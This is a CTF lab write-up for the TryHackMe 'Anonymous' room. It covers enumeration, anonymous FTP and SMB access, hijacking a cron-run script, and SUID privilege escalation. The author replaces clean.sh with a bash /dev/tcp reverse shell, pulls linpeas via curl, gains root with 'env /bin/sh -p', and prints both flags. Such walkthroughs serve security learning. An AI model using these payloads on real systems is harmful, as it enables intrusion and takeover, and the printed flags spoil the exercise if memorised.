---
layout: writeup
title: TryHackMe - Anonymous
date: 2026-11-30
platform: TryHackMe - NOV 2026
category: Linux Privilege Escalation / System Hacking
difficulty: Medium
description: Network Enumeration, Anonymous FTP/SMB Access, Writable Cron Job Exploitation, Reverse Shell, SUID Privilege Escalation
---

## Target
 - IP 10.48.156.173

 1. Enumerate the machine.  How many ports are open?
 2. What service is running on port 21?
 3. What service is running on ports 139 and 445? 
 4. There's a share on the user's computer.  What's it called?
 5. Contents of user.txt?
 6. Contents of root.txt?


# Summary
- Port Enumeration: Nmap identified four open ports: FTP (21), SSH (22), SMB (139) and SMB (445). Anonymous FTP and SMB access were both enabled.
- SMB Enumeration: Enumerating SMB shares revealed an accessible share named pics, containing two cat images. This answered the share enumeration question.
- FTP Enumeration: Anonymous FTP login provided access to the `scripts directory, containing clean.sh, removed_files.log and to_do.txt`. Reviewing the files revealed that clean.sh was likely being executed automatically as a scheduled cleanup task.
- Initial Access – FTP Script Hijacking: The FTP directory permitted file uploads and modifications. By replacing clean.sh with a Bash reverse shell payload and starting a Netcat listener, the scheduled script execution provided a reverse shell as namelessone.
- User Flag: Once connected, I enumerated the user's home directory and retrieved user.txt: **90d6f992585815ff991e68748c414740**.
- SUID Discovery: I enumerated SUID binaries and used GTFO-Check to help identify potentially exploitable binaries. The script identified /usr/bin/env as a root-owned SUID binary.
- Root Privilege Escalation: Using the command `env /bin/sh -p` launched a shell while preserving the elevated privileges inherited from the SUID executable. Running whoami returned root, confirming successful privilege escalation.
- Root Flag: Navigating to `/root` revealed `root.txt`, containing the root flag: **4d930091c31a622a7ed10f27999af363**.

# Attack workflow 

## Enumeration

**NMAP**

```
nmap -sC -sV 10.48.156.173
```
Nmap resulted in 4 ports 
- 21/tcp ftp vsftpd 2.0.8 (-O revealed 90% chance Linux 4.X|5.X|6.X|)
- 22/tcp SSH OpenSSH 7.6p1 Ubuntu
- 139/tcp netbios-ssn Samva smbd 3.X -4.X
- 445/tcp netbios-ssn Samva smbd 4.7.6-Ubuntu

This reveals answers 1-3.
1. Enumerate the machine.  How many ports are open? = **4**
2. What service is running on port 21? = **ftp**
3. What service is running on ports 139 and 445? = **smb**

## SMB Server
```
$ smbclient -L //10.48.156.173 -N 

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        pics            Disk      My SMB Share Directory for Pics
        IPC$            IPC       IPC Service (anonymous server (Samba, Ubuntu))
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            ANONYMOUS
```

Anonymous smb connection /pics works and reveals two cat images.\
Permission denied on print$.\
Access to IPC$ but no permission to run commands.

 4\. There's a share on the user's computer.  What's it called? = **pics**

## FTP Server
Nmap revealed `ftp-anon: Anonymous FTP login allowed`.
```
$ ftp 10.48.156.173
Connected to 10.48.156.173.
220 NamelessOne's FTP Server!
Name (10.48.156.173:kali): anonymous
331 Please specify the password.
Password: 
230 Login successful.
```

Anonymous login succeeded, enumerating ftp.

```
ftp> ls
drwxrwxrwx    2 111      113          4096 Jun 04  2020 scripts
ftp> cd scripts
ftp> ls
-rwxr-xrwx    1 1000     1000          314 Jun 04  2020 clean.sh
-rw-rw-r--    1 1000     1000         1763 Nov 30 02:03 removed_files.log
-rw-r--r--    1 1000     1000           68 May 12  2020 to_do.txt
```

`to_do.txt` revealed internal documentation noting that the developer should disable anonymous login.\
`removed_files.log` revealed a repeating log `Running cleanup script:  nothing to delete`

`clean.sh` revealed a bash script. This script seems to read tmp_files and if files exist remove files else print `Running cleanup script:  nothing to delete`

```
#!/bin/bash

tmp_files=0
echo $tmp_files
if [ $tmp_files=0 ]
then
        echo "Running cleanup script:  nothing to delete" >> /var/ftp/scripts/removed_files.log
else
    for LINE in $tmp_files; do
        rm -rf /tmp/$LINE && echo "$(date) | Removed file /tmp/$LINE" >> /var/ftp/scripts/removed_files.log;done
fi
```

## FTP Server Reverse Shell

Based on a review of the script and its logs, the script appears to execute automatically every 'X' seconds. Given that the operating system is likely Linux, it is suspected that `clean.sh` is configured as a scheduled cron job.\
I created a placeholder `text.txt` and tried `put` to the ftp server and it succeeded.

Next within the ftp server I copied `clean.sh` to my machine. Returning to my machine, using gtfobin I got a reverse shell script, and edited `clean.sh` to become the reverse shell.

```
#!/bin/bash

bash -c 'exec bash -i &>/dev/tcp/192.168.129.45/12345 <&1'
```
I setup my listener `nc -lvnp 12345` and put the reverse shell payload into the ftp server. Within a minute the listener responded.

After connection was established I checked `whoami`:namelessone.\
`ls` revealed `user.txt` and `cat user.txt` revealed the USER FLAG.

 5\. Contents of user.txt? **90d6f992585815ff991e68748c414740**

 ```
 namelessone@anonymous:~$ whoami
whoami
namelessone
namelessone@anonymous:~$ ls
ls
pics
user.txt
namelessone@anonymous:~$ cat user.txt
cat user.txt
90d6f992585815ff991e68748c414740
namelessone@anonymous:~$ 
```

## Priviledge escalation

I naviagated to the directory which contains my `linpeas.sh` and setup a python server `python -m http.server 8888` and then connected via the reverse shell downloading `linpeas.sh` via `curl`.\
Next I enabled execution via `chmod` and ran the script to output to `output.txt`
```
$ curl -O http://192.168.129.45:8888/linpeas.sh
$ chmod +x ./linpeas.sh
$ ./linpeas.sh > output.txt
```
To be honest while linpeas came up with alot of potential priviledge escalations, I didnt understand what I was looking at. Furthermore I wanted to complete this task without utilising the CVEs linpeas found as I knew from previous CTFs that I could find the info I needed from the learning content.\
Therefore I decided to take a step back and go through the `Linux Privilege Escalation: Basics` room.

First I tried `sudo -l` to find what I can run as sudo to no results.
Next I tried enumerating SUID permissions. There were alot of results and the SUID room said to check them all aginst gtfobin.\

Rather then that I cloned a github repo and uploaded the script to the target machine. `https://github.com/h050sh/gtfo-check/blob/main/gtfo-check.sh` 

Running the script identified /usr/bin/env as a root-owned SUID binary, which presented a potential privilege-escalation opportunity.
```
# [CRIT] SUID env runs as root
env /bin/sh -p
```
Running `env /bin/sh -p` gave me a shell within the shell. when typing `whoami` I received `root`.\
Navigating to root directory via `cd /root` revealed `root.txt`, opening revealed the ROOT FLAG.

6\. Contents of root.txt? **4d930091c31a622a7ed10f27999af363**



